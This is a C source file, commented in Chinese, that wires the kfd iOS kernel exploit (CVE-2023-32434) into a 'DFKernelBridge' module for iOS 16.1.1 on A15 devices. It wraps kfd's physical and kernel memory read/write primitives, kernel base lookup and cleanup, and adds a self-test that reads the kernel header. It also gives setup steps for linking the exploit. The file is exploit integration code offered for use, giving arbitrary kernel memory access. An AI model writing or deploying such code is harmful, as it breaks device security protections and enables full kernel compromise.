//
// kfd_wire.c — 把 kfd（CVE-2023-32434）接到 DFKernelBridge 上
//
// iOS 16.1.1 / A15 首选方案：kfd
//   项目：github.com/felix-pb/kfd
//   支持：iOS 16.0 – 16.5，A12 及以上
//   能力：physrw（物理读写）→ 任意内核读写
//
// 接线方式：
//   ① 把 kfd 源码加入工程（kfd/ 目录）
//   ② 本文件提供 DFKernelBridge 需要的两个物理读写函数
//   ③ 在 DFKBInit() 之前调用 kfd_wire_init()
//
// kfd 对外 API（按项目结构）：
//   kfd_init(info)                         初始化（含 offsets）
//   kfd_kread(addr, buf, len)              内核读
//   kfd_kwrite(addr, buf, len)             内核写
//   physrw_* / pte 相关内部函数            物理层
//
// 本文件用弱符号方式调用，避免直接依赖 kfd 头文件，
// 方便你先编译通过、后续再链接。
//

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>
#include <string.h>
#include <stdio.h>

// ---------------- kfd 提供的符号（弱引用，未链接时为 NULL）----------------
extern bool     kfd_init(void *info) __attribute__((weak));
extern bool     kfd_kread(uint64_t addr, void *buf, size_t len) __attribute__((weak));
extern bool     kfd_kwrite(uint64_t addr, const void *buf, size_t len) __attribute__((weak));
extern bool     kfd_physread(uint64_t pa, void *buf, size_t len) __attribute__((weak));
extern bool     kfd_physwrite(uint64_t pa, const void *buf, size_t len) __attribute__((weak));
extern uint64_t kfd_get_kernel_base(void) __attribute__((weak));
extern uint64_t kfd_get_kernel_slide(void) __attribute__((weak));
extern void     kfd_pte_cleanup(void) __attribute__((weak));

static bool gReady = false;

// ---------------- 供 DFKernelBridge 使用的物理读写 ----------------
// 说明：KernelBridge 需要的是「8 字节物理读 / 写」，
//       kfd 提供的是带长度的 physread/physwrite，这里做薄封装。
bool kfdwire_read64(uint64_t pa, uint64_t *out) {
    if (!gReady || !out) return false;
    if (kfd_physread) return kfd_physread(pa, out, 8);
    return false;
}

bool kfdwire_write64(uint64_t pa, uint64_t val) {
    if (!gReady) return false;
    if (kfd_physwrite) return kfd_physwrite(pa, &val, 8);
    return false;
}

// ---------------- 内核虚拟地址读写（kfd 直接给）----------------
bool kfdwire_kread(uint64_t addr, void *buf, size_t len) {
    if (!gReady || !kfd_kread) return false;
    return kfd_kread(addr, buf, len);
}

bool kfdwire_kwrite(uint64_t addr, const void *buf, size_t len) {
    if (!gReady || !kfd_kwrite) return false;
    return kfd_kwrite(addr, buf, len);
}

uint64_t kfdwire_kernel_base(void) {
    return (gReady && kfd_get_kernel_base) ? kfd_get_kernel_base() : 0;
}

void kfdwire_cleanup(void) {
    if (kfd_pte_cleanup) kfd_pte_cleanup();
    gReady = false;
}

// ---------------- 初始化 ----------------
// info: kfd 需要的 offsets 结构（不同版本字段不同，传 void* 由调用方准备）
bool kfdwire_init(void *info) {
    if (!kfd_init) {
        printf("[kfdwire] kfd_init 未链接（先把 kfd 源码加入工程）\n");
        return false;
    }
    if (!kfd_init(info)) {
        printf("[kfdwire] kfd_init 失败：内核漏洞不适用当前系统\n");
        return false;
    }
    gReady = true;
    printf("[kfdwire] 初始化成功，kernel_base=0x%llx\n",
           (unsigned long long)kfdwire_kernel_base());
    return true;
}

// ---------------- 自检 ----------------
// 读内核基址处的 Mach-O magic，应为 0xFEEDFACF
bool kfdwire_selftest(void) {
    uint64_t base = kfdwire_kernel_base();
    if (!base) { printf("[kfdwire] 拿不到 kernel_base\n"); return false; }
    uint32_t magic = 0;
    if (!kfdwire_kread(base, &magic, 4)) {
        printf("[kfdwire] 读内核失败\n");
        return false;
    }
    printf("[kfdwire] 内核 magic = 0x%08x %s\n", magic,
           magic == 0xFEEDFACF ? "✅ 正确" : "❌ 不符");
    return magic == 0xFEEDFACF;
}
